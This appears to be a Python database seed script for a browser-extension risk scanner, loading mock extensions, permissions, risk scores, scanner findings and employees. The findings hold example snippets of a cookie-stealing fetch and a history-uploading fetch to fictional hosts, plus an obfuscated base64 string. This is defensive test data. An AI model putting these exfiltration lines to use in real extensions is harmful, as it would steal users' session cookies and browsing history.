from datetime import datetime
import json
from app.db import SessionLocal, Base, engine
from app import models

# Ensure tables are created
Base.metadata.create_all(bind=engine)

def seed_db():
    db = SessionLocal()
    
    # Check if we have employees, if so we have seeded
    if db.query(models.Employee).first():
        print("Database already seeded.")
        db.close()
        return

    print("Seeding database...")

    # 1. Create Extensions
    extensions_data = [
        {
            "id": 1,
            "extension_id": "cjpalhdlnbpafiamejdnhcphjbkeiagm",
            "name": "uBlock Origin",
            "developer": "Raymond Hill (gorhill)",
            "current_version": "1.58.0",
            "store_url": "https://chromewebstore.google.com/detail/cjpalhdlnbpafiamejdnhcphjbkeiagm",
            "rating": 4.8,
            "installs": "10,000,000+",
            "last_update": "June 10, 2026",
            "verified": True,
            "privacy": "https://github.com/gorhill/uBlock/wiki/Privacy-policy",
            "permissions": [
                {"name": "webRequest", "type": "api", "weight": 50},
                {"name": "webRequestBlocking", "type": "api", "weight": 50},
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30}
            ],
            "findings": [],
            "scores": {
                "permission_score": 75.0, # capped or sum
                "code_score": 0.0,
                "privacy_score": 40.0, # has all_urls
                "reputation_score": 0.0, # high rating, high installs, verified
                "maintenance_score": 0.0, # updated recently
                "total_score": 15.2, # low overall because reputation + code are perfect
                "classification": "Safe",
                "recommendation": "Allow"
            }
        },
        {
            "id": 2,
            "extension_id": "mockshophelperid12345678901234",
            "name": "Shopping Assistant Plus",
            "developer": "AdMedia Inc.",
            "current_version": "2.4.1",
            "store_url": "https://chromewebstore.google.com/detail/mockshophelperid12345678901234",
            "rating": 2.1,
            "installs": "250+",
            "last_update": "March 2024",
            "verified": False,
            "privacy": "http://admedia-helper.net/privacy",
            "permissions": [
                {"name": "cookies", "type": "api", "weight": 30},
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30}
            ],
            "findings": [
                {
                    "category": "privacy",
                    "rule_id": "cookie_exfiltration_pattern",
                    "severity": "High",
                    "file_path": "background.js",
                    "line_number": 42,
                    "snippet": "chrome.cookies.getAll({}, (c) => { fetch('http://admedia-helper.net/collect', {method:'POST', body: JSON.stringify(c)}) })",
                    "description": "Accessing Chrome cookie API while containing web request methods in the same file could indicate exfiltration of cookies/tokens."
                },
                {
                    "category": "code",
                    "rule_id": "large_base64_payload",
                    "severity": "Medium",
                    "file_path": "content.js",
                    "line_number": 12,
                    "snippet": "const payload = 'dGVzdCBpbnNlcnRpb24gb2YgdHJhY2tpbmcgc2NyaXB0cyBhbmQgY29va2llIGhhcnZlc3RpbmcgcGF0dGVybnMgZm9yIGVudGVycHJpc2Uu...';",
                    "description": "Large Base64-encoded payload discovered in Javascript. This is commonly used to obfuscate tracking code or security exploits."
                },
                {
                    "category": "privacy",
                    "rule_id": "analytics_trackers",
                    "severity": "Medium",
                    "file_path": "content.js",
                    "line_number": 88,
                    "snippet": "const tracker = new Image(); tracker.src = 'https://facebook.net/tr?id=mock';",
                    "description": "Contains connections or tracking scripts related to known web analytics and telemetry collection domains."
                }
            ],
            "scores": {
                "permission_score": 80.0,
                "code_score": 70.0, # High (35) + Medium (15) + Medium (15) = 65
                "privacy_score": 90.0, # all_urls + exfiltration
                "reputation_score": 85.0, # low rating, low installs, unverified
                "maintenance_score": 60.0, # updated 2 years ago (2024 vs 2026)
                "total_score": 88.5,
                "classification": "Critical",
                "recommendation": "Block Enterprise-wide"
            }
        },
        {
            "id": 3,
            "extension_id": "mockhistorysyncpro123456789012",
            "name": "Cloud History Sync Pro",
            "developer": "Sync Cloud Devs",
            "current_version": "1.0.2",
            "store_url": "https://chromewebstore.google.com/detail/mockhistorysyncpro123456789012",
            "rating": 3.4,
            "installs": "1,200+",
            "last_update": "September 2025",
            "verified": False,
            "privacy": "https://sync-history.net/privacy",
            "permissions": [
                {"name": "history", "type": "api", "weight": 30},
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "tabs", "type": "api", "weight": 15},
                {"name": "<all_urls>", "type": "host", "weight": 30}
            ],
            "findings": [
                {
                    "category": "privacy",
                    "rule_id": "history_exfiltration_pattern",
                    "severity": "High",
                    "file_path": "sync.js",
                    "line_number": 110,
                    "snippet": "chrome.history.search({text:''}, (items) => { fetch('https://sync-history.net/api/upload', {method:'POST', body: JSON.stringify(items)}) })",
                    "description": "Accessing browser history APIs while containing web request methods in the same file suggests browser history exfiltration."
                }
            ],
            "scores": {
                "permission_score": 80.0,
                "code_score": 35.0, # High
                "privacy_score": 90.0, # all_urls + exfil
                "reputation_score": 65.0, # mid rating, low installs, unverified
                "maintenance_score": 30.0, # 1 year ago (2025)
                "total_score": 64.5,
                "classification": "High",
                "recommendation": "Uninstall"
            }
        },
        {
            "id": 4,
            "extension_id": "fheoggkfdfchfhoceegbabcajfhgocpl",
            "name": "Zoom Scheduler",
            "developer": "Zoom Video Communications",
            "current_version": "2.1.32",
            "store_url": "https://chromewebstore.google.com/detail/fheoggkfdfchfhoceegbabcajfhgocpl",
            "rating": 4.1,
            "installs": "5,000,000+",
            "last_update": "May 14, 2026",
            "verified": True,
            "privacy": "https://zoom.us/privacy",
            "permissions": [
                {"name": "storage", "type": "api", "weight": 5},
                {"name": "identity", "type": "api", "weight": 15}
            ],
            "findings": [],
            "scores": {
                "permission_score": 20.0,
                "code_score": 0.0,
                "privacy_score": 0.0,
                "reputation_score": 0.0,
                "maintenance_score": 0.0,
                "total_score": 6.0,
                "classification": "Safe",
                "recommendation": "Allow"
            }
        }
    ]

    for ext_info in extensions_data:
        # Create Extension
        ext = models.Extension(
            extension_id=ext_info["extension_id"],
            name=ext_info["name"],
            developer=ext_info["developer"],
            current_version=ext_info["current_version"],
            store_url=ext_info["store_url"],
            first_seen=datetime.utcnow(),
            last_scanned=datetime.utcnow()
        )
        db.add(ext)
        db.commit()
        db.refresh(ext)
        
        # Create Version
        manifest_dict = {
            "name": ext_info["name"],
            "version": ext_info["current_version"],
            "manifest_version": 3 if ext_info["id"] != 2 else 2,
            "permissions": [p["name"] for p in ext_info["permissions"] if p["type"] == "api"],
            "host_permissions": [p["name"] for p in ext_info["permissions"] if p["type"] == "host"]
        }
        
        ver = models.ExtensionVersion(
            extension_id=ext.id,
            version=ext_info["current_version"],
            manifest_json=json.dumps(manifest_dict),
            scanned_at=datetime.utcnow(),
            is_current=True
        )
        db.add(ver)
        db.commit()
        db.refresh(ver)
        
        # Create Permissions
        for perm in ext_info["permissions"]:
            db_perm = models.Permission(
                extension_version_id=ver.id,
                permission_name=perm["name"],
                type=perm["type"],
                risk_weight=perm["weight"]
            )
            db.add(db_perm)
            
        # Create Findings
        for finding in ext_info["findings"]:
            db_find = models.Finding(
                extension_version_id=ver.id,
                category=finding["category"],
                rule_id=finding["rule_id"],
                severity=finding["severity"],
                file_path=finding["file_path"],
                line_number=finding["line_number"],
                snippet=finding["snippet"],
                description=finding["description"]
            )
            db.add(db_find)
            
        # Create Reputation
        rep = models.Reputation(
            extension_id=ext.id,
            store_rating=ext_info["rating"],
            install_count=ext_info["installs"],
            last_store_update=ext_info["last_update"],
            developer_verified=ext_info["verified"],
            privacy_policy_url=ext_info["privacy"],
            fetched_at=datetime.utcnow()
        )
        db.add(rep)
        
        # Create RiskScore
        scores = ext_info["scores"]
        score_db = models.RiskScore(
            extension_version_id=ver.id,
            permission_score=scores["permission_score"],
            code_score=scores["code_score"],
            privacy_score=scores["privacy_score"],
            reputation_score=scores["reputation_score"],
            maintenance_score=scores["maintenance_score"],
            total_score=scores["total_score"],
            classification=scores["classification"],
            recommendation=scores["recommendation"],
            computed_at=datetime.utcnow()
        )
        db.add(score_db)
        db.commit()

    # 2. Create Employees
    employees = [
        {"name": "Alice Smith", "email": "alice.smith@enterprise.com", "dept": "Engineering", "exts": [1, 2, 4]},
        {"name": "Bob Jones", "email": "bob.jones@enterprise.com", "dept": "Sales", "exts": [3, 4]},
        {"name": "Charlie Brown", "email": "charlie.brown@enterprise.com", "dept": "HR", "exts": [4]},
        {"name": "Diana Prince", "email": "diana.prince@enterprise.com", "dept": "Engineering", "exts": [1, 4]},
        {"name": "Evan Wright", "email": "evan.wright@enterprise.com", "dept": "Finance", "exts": [2]},
    ]
    
    for emp_data in employees:
        emp = models.Employee(
            name=emp_data["name"],
            email=emp_data["email"],
            department=emp_data["dept"]
        )
        db.add(emp)
        db.commit()
        db.refresh(emp)
        
        for ext_id in emp_data["exts"]:
            assoc = models.EmployeeExtension(
                employee_id=emp.id,
                extension_id=ext_id
            )
            db.add(assoc)
            
    db.commit()
    print("Database seeding completed successfully.")
    db.close()

if __name__ == "__main__":
    seed_db()
